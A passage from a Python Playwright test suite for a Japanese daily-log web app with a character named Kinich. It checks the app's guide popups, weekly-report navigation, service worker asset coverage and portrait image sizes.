        page.wait_for_function("document.body.dataset.state === 'ready'", timeout=10_000)
        self.assertEqual(self.bubble(page), page.evaluate("kinichOnly(candidates('setup.done')[0])"))  # 先に彼の一言
        self.assertIsNone(self.guide(page))
        page.wait_for_function("document.getElementById('guide').open", timeout=15_000)
        self.assertEqual(self.guide(page), self.RECORDS_GUIDE)

    def test_guide_records_waits_for_answers_and_undo(self):
        """仕事終わりの記録では、調子とタスクを聞かれている間は出さない。取り消した・ほかの画面へ移ったときは、次に記録したときに出す"""
        page = self.clock_page(18, 0, "#home", day=30, init_script=GUIDE_NEW)
        page.click("#record-acts button >> nth=0")
        page.click("#toast .undo")
        page.clock.run_for(12000)
        self.assertIsNone(self.guide(page))
        page.evaluate("pressRecord('dinner')")
        page.evaluate("location.hash = '#tasks'")
        page.clock.run_for(12000)
        page.evaluate("location.hash = '#home'")
        page.clock.run_for(12000)
        self.assertIsNone(self.guide(page))
        page.evaluate("pressRecord('work_end')")
        page.clock.run_for(12000)
        self.assertEqual([self.guide(page), page.is_visible("#bubble-mood")], [None, True])
        page.click("#bubble-mood [data-mood=good]")
        page.clock.run_for(12000)
        self.assertEqual(self.guide(page), ["押すと、その日の記録をまとめて見られます", "あとで"])
        page.click("#guide-later")
        self.assertEqual([self.guide(page), json.loads(page.evaluate("localStorage.getItem('db.guide')"))["records"]["shown"]], [None, 1])

    def test_guide_weekly_mark_only_when_readable(self):
        """週報の案内：ホームで、まだ読んでいない週報を読めるときだけ。印を押すと週次サマリーへ移る。週報を使わない人・聞かれている間は出さない"""
        parts = {"headline": "いい週だった。", "items": [{"text": "資料を書いた。", "days": ["木"]}], "next": None, "aside": None}
        week = {"2026-11-23": {"parts": parts, "tone": "client", "v": "weekly-v2", "level": "normal", "at": 1, "unread": True}}
        put = GUIDE_NEW + "if (!localStorage.getItem('db.weekly')) localStorage.setItem('db.weekly', %s);" % json.dumps(json.dumps(week))
        off = self.clock_page(9, 0, "#home", day=30, init_script=put + "localStorage.setItem('db.prefs', JSON.stringify({ weekly: false }));")
        off.clock.run_for(1000)
        self.assertIsNone(self.guide(off))
        page = self.clock_page(9, 0, "#home", day=30, init_script=put)
        page.clock.run_for(1000)
        self.assertEqual(self.guide(page), ["キィニチの週報は、ここから読めます", "あとで"])
        self.assertEqual(page.get_attribute("#guide-hit", "aria-label"), "週次サマリー")
        page.click("#guide-hit")
        page.clock.run_for(500)
        self.assertEqual([self.guide(page), page.evaluate("location.hash"), page.is_visible("#view-summary")], [None, "#summary", True])
        self.assertTrue(json.loads(page.evaluate("localStorage.getItem('db.guide')"))["weekly"]["done"])

    def test_sw_assets_all_exist_and_cover_app_files(self):
        sw = (APP_DIR / "sw.js").read_text(encoding="utf-8")
        import re
        assets = re.findall(r"'\./([^']+)'", sw.split("const ASSETS = [", 1)[1].split("];", 1)[0])
        for a in assets:
            self.assertTrue((APP_DIR / a).is_file(), a)  # 1つでも欠けると Service Worker の更新が止まる
        for f in list(APP_DIR.glob("*.js")) + list(APP_DIR.glob("*.html")) + list(APP_DIR.glob("*.css")):
            if f.name != "sw.js":
                self.assertIn(f.name, assets, f.name)

    def test_start_portrait_list_matches_files(self):
        """最初から入っている立ち絵（D-222）：書いた画像が全部あり、大きさも合っている。書いていない画像が残っていない"""
        page = self.clock_page(11, 0, "#home")
        got = page.evaluate("""async () => { const d = PORTRAIT_DEFAULT; if (!d) return null;
          const size = async (x) => { const i = new Image(); i.src = x.src; await i.decode(); return [i.naturalWidth, i.naturalHeight]; };
          const all = [d.base, ...Object.values(d.faces || {})];
          return { ids: Object.keys(d.faces || {}).filter((k) => !['morning', 'work', 'worried', 'soft', 'late', 'trouble', 'shy'].includes(k)),
            files: all.map((x) => x.src), want: all.map((x) => [x.w, x.h]), have: await Promise.all(all.map(size)), ratio: all.map((x) => Math.abs((x.w / x.h) / (d.base.w / d.base.h) - 1) < 0.01) }; }""")
        files = sorted("img/portrait/" + f.name for f in (APP_DIR / "img" / "portrait").glob("*")) if (APP_DIR / "img" / "portrait").is_dir() else []
        self.assertEqual(sorted(got["files"]) if got else [], files)
        if got:
            self.assertEqual([got["ids"], got["have"], all(got["ratio"])], [[], got["want"], True])


if __name__ == "__main__":
    unittest.main()
